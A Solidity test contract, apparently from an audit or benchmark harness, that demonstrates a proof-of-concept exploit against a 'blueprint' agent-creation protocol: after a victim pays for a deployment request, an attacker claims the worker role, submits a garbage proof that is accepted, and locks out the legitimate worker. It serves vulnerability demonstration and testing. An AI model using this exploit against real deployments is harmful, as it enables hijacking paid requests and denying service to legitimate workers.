// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_213_L08_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Normal admin configuration: enable payment token and set create-agent fee.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1e18);

        // Victim funds and approves the protocol, then creates a paid agent with a public worker.
        mockToken.mint(victim, 10e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        vm.prank(victim);
        bytes32 requestID = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            dummyAddress,
            "serverURL",
            address(mockToken)
        );

        // Attacker claims the worker role for the victim's deployment request.
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, requestID);

        // Attacker submits a garbage proof, finalizing the request as GeneratedProof.
        vm.prank(attacker);
        blueprint.submitProofOfDeployment(projectId, requestID, "garbage-proof");

        // Harmful outcome: arbitrary proof is accepted and stored.
        assertEq(blueprint.getDeploymentProof(requestID), "garbage-proof");

        // The legitimate worker can no longer submit a valid proof.
        vm.prank(workerAddress);
        vm.expectRevert();
        blueprint.submitProofOfDeployment(projectId, requestID, "valid-proof");
    }
}
